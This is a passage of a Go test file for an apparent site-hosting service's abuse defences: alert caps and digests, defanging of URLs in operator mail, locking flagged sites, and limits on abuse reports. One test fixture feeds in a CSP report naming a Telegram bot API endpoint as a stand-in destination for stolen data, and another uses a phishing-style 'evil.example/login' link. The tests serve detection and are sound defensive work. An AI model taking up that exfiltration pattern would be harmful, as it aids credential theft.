	req.Header.Set("Content-Type", ct)
	e.public(t, bearer(req, "sbp_tok"))
	svc := e.api.SiteService()
	info, _ := svc.Info(id)
	if len(info.Findings) == 0 || info.Findings[0].Path != "index.html" || info.Findings[0].Rule == "" {
		t.Fatalf("findings %+v", info.Findings)
	}
	if err := svc.ClearFindings(id, "older"); !errors.Is(err, ext.ErrFindingsChanged) {
		t.Fatalf("a dismissal of other findings = %v", err)
	}
	if err := svc.ClearFindings(id, info.FindingsKey); err != nil {
		t.Fatal(err)
	}
	if info, _ := svc.Info(id); len(info.Findings) != 0 {
		t.Error("findings survive a dismissal")
	}
	e.st.AddReport(store.Report{Target: "t", Reason: "r"})
	reps, err := svc.Reports()
	if err != nil || len(reps) != 1 || reps[0].Via != store.ReportViaAPI {
		t.Errorf("reports %+v %v", reps, err)
	}
}

var _ forms.Sender = (*recSender)(nil)

// A hold is never delayed by the caps; an unverified tripwire event never
// spends them.
func TestAlertPriorities(t *testing.T) {
	e, _, rs := abuseEnv(t, true)
	al := e.api.alerts
	armed := false
	al.after = func(time.Duration, func()) { armed = true }
	for i := 0; i < alertBurst; i++ {
		al.notify(alertEvent{key: fmt.Sprintf("s%d", i), subject: "fill", body: "b"})
	}
	al.notify(alertEvent{key: "s0", subject: "held one", body: "b", priority: true})
	al.notify(alertEvent{key: "forged", subject: "unverified", body: "b", digestOnly: true})
	al.wg.Wait()
	rs.mu.Lock()
	var subjects []string
	for _, m := range rs.sent {
		subjects = append(subjects, string(m.Data))
	}
	rs.mu.Unlock()
	joined := strings.Join(subjects, "\n")
	if !strings.Contains(joined, "held one") {
		t.Error("a hold waited behind the cap")
	}
	if strings.Contains(joined, "unverified") || !armed {
		t.Error("an unverified event was mailed at once instead of going to the digest")
	}
}

// The tripwire sends an unverified report to the digest.
func TestUnverifiedTripwireGoesToTheDigest(t *testing.T) {
	e2, _, rs2 := abuseEnv(t, false)
	e2.api.alerts.after = func(time.Duration, func()) {}
	id, _, _ := cleanSite(t, e2, nil)
	cspReportFor(t, e2, id+".sitebin.example", "https://api.telegram.org/bot1", "")
	e2.api.alerts.wg.Wait()
	rs2.mu.Lock()
	n := len(rs2.sent)
	rs2.mu.Unlock()
	if n != 0 {
		t.Error("an unverified tripwire report was mailed at once")
	}
}

func TestReportMailDefangsTheReason(t *testing.T) {
	e, _, rs := abuseEnv(t, false)
	body := `{"target":"x.example","reason":"see https://evil.example/login now"}`
	e.public(t, httptest.NewRequest("POST", "/api/report", strings.NewReader(body)))
	e.api.alerts.wg.Wait()
	m := rs.last(t)
	if strings.Contains(string(m.Data), "https://evil") || strings.Contains(mailText(t, m), "evil.example") {
		t.Errorf("a live URL from the reason reached the mail:\n%s", m.Data)
	}
}

func TestWebDAVDeleteRefusedOnceTheSiteIsLocked(t *testing.T) {
	e, _, _ := abuseEnv(t, false)
	id, _, _ := cleanSite(t, e, map[string]string{"webdav": "true"})
	site, _ := e.st.ByViewID(id)
	fsys := newSiteFS(e.st, site, false) // a request that passed its gate
	e.st.SetLock(site, &store.SiteLock{By: store.LockByScanner})
	if err := fsys.RemoveAll(nil, "index.html"); !os.IsPermission(err) {
		t.Errorf("RemoveAll = %v", err)
	}
	if err := fsys.Mkdir(nil, "d", 0o755); !os.IsPermission(err) {
		t.Errorf("Mkdir = %v", err)
	}
	if _, err := os.Stat(site.ContentDir() + "/index.html"); err != nil {
		t.Error("the evidence was deleted")
	}
}

// A held write failed for its caller, but it happened, and who made it is
// the first thing the operator asks: the trail records it.
func TestHeldWritesAreInTheTrail(t *testing.T) {
	e, fp, _ := abuseEnv(t, false)
	// a held creation
	body, ct := filesBody(t, nil, map[string]string{"index.html": kitHTML}, nil)
	req := httptest.NewRequest("POST", "/api/sites", body)
	req.Header.Set("Content-Type", ct)
	req.RemoteAddr = "203.0.113.9:4444"
	e.public(t, bearer(req, "sbp_tok"))
	created := e.trail(t, createdID(t, fp))
	if len(created) == 0 || created[0].Action != provenance.ActionCreate {
		t.Fatalf("held creation not in the trail: %+v", created)
	}
	// a held upload
	id, edit, _ := cleanSite(t, e, nil)
	body, ct = filesBody(t, nil, map[string]string{"index.html": kitHTML}, nil)
	req = httptest.NewRequest("POST", "/api/sites/"+edit+"/files", body)
	req.Header.Set("Content-Type", ct)
	if w := e.public(t, bearer(req, "sbp_tok")); w.Code != 403 {
		t.Fatalf("upload = %d", w.Code)
	}
	last := lastEntry(t, e.trail(t, id))
	if last.Action != provenance.ActionUpload || !strings.Contains(last.Detail, "index.html") || !strings.Contains(last.Detail, "held for review") {
		t.Errorf("held upload entry %+v", last)
	}
}

// ---- the cluster's alerter ----

// clusterMailEnv is an instance with the forms mailer and a recipient, each
// alerter with a recording sender of its own: the cluster's, then the abuse
// alerts'.
func clusterMailEnv(t *testing.T) (*env, *recSender, *recSender) {
	t.Helper()
	e := newEnv(t, map[string]string{
		"SITEBIN_FORMS_SMTP_HOST": "smtp.test", "SITEBIN_FORMS_SMTP_FROM": "noreply@sitebin.example",
		"SITEBIN_ABUSE_ALERTS_TO": "office@operator.example",
	})
	cl, ab := &recSender{}, &recSender{}
	e.api.clusterAlerts.send, e.api.alerts.send = cl, ab
	return e, cl, ab
}

// The cluster's mail has a prefix of its own, and the abuse alerts keep
// theirs, byte for byte.
func TestClusterAlerterPrefix(t *testing.T) {
	e, cl, ab := clusterMailEnv(t)
	if !e.api.MailOperator("node-f:behind", "node-f is more than 5 minutes behind the writer", "Applied: 3.120\n") {
		t.Fatal("MailOperator = false with a mailer and a recipient")
	}
	e.api.alerts.notify(alertEvent{key: "site-a", subject: "Flagged: site-a", body: "b"})
	e.api.clusterAlerts.wg.Wait()
	e.api.alerts.wg.Wait()
	if cl.count() != 1 || ab.count() != 1 {
		t.Fatalf("%d cluster and %d abuse mails, want one each", cl.count(), ab.count())
	}
	m := cl.last(t)
	if raw := string(m.Data); !strings.Contains(raw, "Subject: [sitebin cluster] node-f is more than 5 minutes behind the writer\r\n") ||
		strings.Contains(strings.ToLower(raw), "text/html") || m.To != "office@operator.example" {
		t.Errorf("the cluster mail to %s:\n%s", m.To, raw)
	}
	if raw := string(ab.last(t).Data); !strings.Contains(raw, "Subject: [sitebin abuse] Flagged: site-a\r\n") {
		t.Errorf("the abuse mail:\n%s", raw)
	}
}

// The cluster's mail is plain text in which every URL is defanged; what
// is no URL, a position or a version, stays as it is.
func TestClusterMailDefangsURLs(t *testing.T) {
	e, cl, _ := clusterMailEnv(t)
	e.api.MailOperator("node-f:behind", "see https://evil.example/x", "see https://evil.example/login and HTTP://Other.example/\nApplied: 3.120, version 1.2.3\n")
	e.api.clusterAlerts.wg.Wait()
	m := cl.last(t)
	txt := mailText(t, m)
	for _, bad := range []string{"https://", "evil.example", "Other.example"} {
		if strings.Contains(txt, bad) || strings.Contains(string(m.Data), bad) {
			t.Errorf("the mail holds %q:\n%s", bad, m.Data)
		}
	}
	for _, want := range []string{"hxxps://evil[.]example/login", "hxxp://Other[.]example/", "3.120", "1.2.3"} {
		if !strings.Contains(txt, want) {
			t.Errorf("the mail lacks %q:\n%s", want, txt)
		}
	}
}

// Each alerter has its own hour: a full hour of abuse alerts holds no
// cluster mail back, nor the other way round, and the cluster's per-key
// hour sends a second mail of a key to its own digest, which says what it
// is.
func TestClusterMailHasItsOwnBudget(t *testing.T) {
	e, cl, ab := clusterMailEnv(t)
	var clusterDigest, abuseDigest func()
	e.api.clusterAlerts.after = func(_ time.Duration, f func()) { clusterDigest = f }
	e.api.alerts.after = func(_ time.Duration, f func()) { abuseDigest = f }
	for i := 0; i < alertBurst; i++ {
		e.api.alerts.notify(alertEvent{key: fmt.Sprintf("site-%d", i), subject: "abuse", body: "b"})
	}
	for i := 0; i < alertBurst; i++ {
		if !e.api.MailOperator(fmt.Sprintf("node-%d:behind", i), fmt.Sprintf("node-%d is behind", i), "b") {
			t.Fatalf("cluster mail %d was not sent", i)
		}
	}
	if !e.api.MailOperator("node-0:behind", "node-0 is behind again", "b") {
		t.Fatal("a mail held for the digest counts as not sent")
	}
	e.api.alerts.notify(alertEvent{key: "site-x", subject: "abuse past the hour", body: "b"})
	e.api.clusterAlerts.wg.Wait()
	e.api.alerts.wg.Wait()
	if cl.count() != alertBurst {
		t.Errorf("%d cluster mails at once, want %d: the abuse alerts used up its hour", cl.count(), alertBurst)
	}
	if ab.count() != alertBurst {
		t.Errorf("%d abuse mails at once, want %d", ab.count(), alertBurst)
	}
	if clusterDigest == nil || abuseDigest == nil {
		t.Fatal("a digest was not armed")
	}
	clusterDigest()
	e.api.clusterAlerts.wg.Wait()
	m := cl.last(t)
	txt := mailText(t, m)
	if !strings.Contains(string(m.Data), "Subject: [sitebin cluster] Digest: 1 event(s)") || !strings.Contains(txt, "node-0 is behind again") ||
		strings.Contains(txt, "abuse") {
		t.Errorf("the cluster digest:\n%s", m.Data)
	}
	if ab.count() != alertBurst {
		t.Error("the cluster's digest went to the abuse alerter")
	}
}

// The community build has no cluster: nothing in the core mails about one,
// so an instance's abuse alert leaves the cluster's alerter silent. Asked
// without a mailer or a recipient, MailOperator sends nothing and says so.
func TestMailOperatorCommunityPath(t *testing.T) {
	e, cl, ab := clusterMailEnv(t)
	e.createSite(t, nil, map[string]string{"index.html": kitHTML})
	e.api.alerts.wg.Wait()
	e.api.clusterAlerts.wg.Wait()
	if ab.count() == 0 || cl.count() != 0 {
		t.Errorf("%d abuse and %d cluster mails, want the abuse alert only", ab.count(), cl.count())
	}

	for name, vars := range map[string]map[string]string{
		"no mailer":    {"SITEBIN_ABUSE_ALERTS_TO": "office@operator.example"},
		"no recipient": {"SITEBIN_FORMS_SMTP_HOST": "smtp.test", "SITEBIN_FORMS_SMTP_FROM": "noreply@sitebin.example"},
	} {
		t.Run(name, func(t *testing.T) {
			e := newEnv(t, vars)
			rs := &recSender{}
			if e.api.clusterAlerts.send != nil {
				e.api.clusterAlerts.send = rs
			}
			if e.api.MailOperator("node-f:behind", "s", "b") {
				t.Error("MailOperator = true")
			}
			e.api.clusterAlerts.wg.Wait()
			if rs.count() != 0 {
				t.Error("a mail was sent")
			}
		})
	}
}

// The instance's budget of reports is spent by reports that are kept, and
// those naming no site here leave the others theirs. Once it is spent, the
// answer names the abuse address, and the operator is told.
func TestReportBudgetIsSpentByReportsThatAreKept(t *testing.T) {
	e := newEnv(t, map[string]string{
		"SITEBIN_FORMS_SMTP_HOST": "smtp.test", "SITEBIN_FORMS_SMTP_FROM": "noreply@sitebin.example",
		"SITEBIN_ABUSE_ALERTS_TO": "office@operator.example", "SITEBIN_ABUSE_CONTACT": "abuse@sitebin.example",
	})
	rs := &recSender{}
	e.api.alerts.send = rs
	n := 0
	report := func(target, reason string) *httptest.ResponseRecorder {
		n++
		b, _ := json.Marshal(map[string]string{"target": target, "reason": reason})
		req := httptest.NewRequest("POST", "/api/report", bytes.NewReader(b))
		req.Header.Set("X-Forwarded-For", fmt.Sprintf("10.%d.%d.1", n/256, n%256))
		return e.public(t, req)
	}
	for range 300 {
		if w := report("", ""); w.Code != 400 {
			t.Fatalf("an empty report = %d %s, want 400", w.Code, w.Body)
		}
	}
	var full *httptest.ResponseRecorder
	for i := 0; i < 300 && full == nil; i++ {
		if w := report(fmt.Sprintf("https://elsewhere.example/%d", i), "phishing"); w.Code != 202 {
			full = w
		}
	}
	if full == nil || full.Code != 429 || !strings.Contains(full.Body.String(), "abuse@sitebin.example") {
		t.Fatalf("a spent budget = %v, want 429 with the abuse address", full)
	}
	report("https://elsewhere.example/again", "phishing")
	c := e.createSite(t, nil, map[string]string{"index.html": "x"})
	if w := report(c.ViewURL, "phishing"); w.Code != 202 {
		t.Errorf("a report about a site here = %d %s, want 202", w.Code, w.Body)
	}
	e.api.alerts.wg.Wait()
	told := 0
	for _, m := range rs.sent {
		if strings.Contains(mailText(t, m), "Abuse reports are being refused") {
			told++
		}
	}
	if told != 1 {
		t.Errorf("the operator is told %d times that reports are refused, want once", told)
	}
}
